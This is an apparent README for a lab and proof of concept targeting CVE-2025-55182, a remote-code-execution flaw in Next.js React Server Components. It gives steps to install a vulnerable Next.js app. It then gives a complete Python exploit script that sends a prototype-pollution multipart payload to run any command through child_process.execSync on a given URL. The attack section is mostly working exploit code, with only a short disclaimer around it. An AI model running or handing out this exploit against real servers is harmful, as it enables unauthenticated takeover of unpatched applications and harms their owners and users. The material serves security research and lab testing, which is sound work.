# React2Shell (CVE-2025-55182) - RCE Lab & PoC

A complete educational laboratory and Proof-of-Concept (PoC) for **CVE-2025-55182**, a critical Remote Code Execution (RCE) vulnerability in Next.js (versions < 15.0.4) involving React Server Components (RSC).

This repository contains:
1.  **Vulnerable Lab Setup:** Instructions to build a vulnerable Next.js application from scratch.
2.  **Exploit Script:** A Python script to trigger Unauthenticated RCE using the "Universal" prototype pollution payload.

> **⚠️ DISCLAIMER:** This project is for educational purposes, security research, and authorized testing only. Do not use this against systems you do not own.

---

## 🛠️ Phase 1: Setting Up the Victim (The Lab)

Follow these steps to create a local Next.js environment vulnerable to this specific CVE.

### 1. Prerequisites
* Node.js (v18 or higher)
* npm

### 2. Create the Application
Generate a standard Next.js app using the App Router.

```bash
npx create-next-app@latest react2shell-lab
# Select the defaults:
# - TypeScript: Yes
# - ESLint: Yes
# - Tailwind: Yes
# - App Router: YES (Required for vulnerability)
```

### 3. Downgrade to Vulnerable Versions
The default installation uses the latest secure version. You must force-install the vulnerable packages (Next.js 15.0.0 and React 19 RC).

```cd react2shell-lab
npm install next@15.0.0 react@19.0.0-rc-66855b96-20241106 react-dom@19.0.0-rc-66855b96-20241106 --force
```

### 4. Fix the "Geist Font" Crash
The modern template expects newer font features that crash the older version of Next.js. You must clean the layout.tsx file.

Open app/layout.tsx and replace its entire content with this:

```import type { Metadata } from "next";
import "./globals.css";

export const metadata: Metadata = {
  title: "Vulnerable App",
  description: "CVE-2025-55182 Lab",
};

export default function RootLayout({
  children,
}: Readonly<{
  children: React.ReactNode;
}>) {
  return (
    <html lang="en">
      <body>
        {children}
      </body>
    </html>
  );
}
```

### 5. Start the Server
Run the development server.
```npm run dev
```
The target is now live at http://localhost:3000.

### 💥 Phase 2: The Attack (Exploitation)
The exploit uses a Prototype Pollution gadget chain in the React "Flight" protocol to hijack the internal _response object and inject a command into child_process.execSync.

The Exploit Script (exploit.py)
Create a file named exploit.py and paste the following code:

```import requests
import sys

def exploit(target_url, command):
    print(f"[*] Target: {target_url}")
    print(f"[*] Command: {command}")

    # Boundary for the multipart request
    boundary = "----WebKitFormBoundaryx8jO2oVc6SWP3Sad"
    
    headers = {
        "Next-Action": "x", # Triggers the action processing
        "Content-Type": f"multipart/form-data; boundary={boundary}",
        "User-Agent": "React2Shell-PoC"
    }

    # Escape quotes for the injection payload
    safe_command = command.replace("'", "\\'")

    # The Payload:
    # 1. "then":"$1:__proto__:then" -> Triggers promise resolution on the prototype
    # 2. "_response" -> overwrites internal React state
    # 3. _prefix -> Injects the Node.js command via process.mainModule
    payload_json = (
        '{"then":"$1:__proto__:then","status":"resolved_model",'
        '"reason":-1,"value":"{\\"then\\":\\"$B1337\\"}","'
        '_response":{"_prefix":"process.mainModule.require(\'child_process\')'
        f'.execSync(\'{safe_command}\');","_formData":{"get":"$1:constructor:constructor"}}}'
    )

    body = (
        f"--{boundary}\r\n"
        'Content-Disposition: form-data; name="0"\r\n\r\n'
        f"{payload_json}\r\n"
        f"--{boundary}\r\n"
        'Content-Disposition: form-data; name="1"\r\n\r\n'
        '"$@0"\r\n'
        f"--{boundary}--\r\n"
    )

    try:
        response = requests.post(target_url, data=body, headers=headers, timeout=5)
        # A 500 error usually means the exploit executed and then crashed the stream
        if response.status_code == 500:
            print("[+] Exploit sent! (Server crashed 500, which indicates success in Dev mode)")
            print("[*] Check your target for side effects.")
        else:
            print(f"[-] Received status {response.status_code}. Target might be patched.")
            
    except requests.exceptions.RequestException as e:
        print(f"[!] Connection error: {e}")

if __name__ == "__main__":
    if len(sys.argv) < 3:
        print("Usage: python3 exploit.py <url> <command>")
        sys.exit(1)
    exploit(sys.argv[1], sys.argv[2])
```
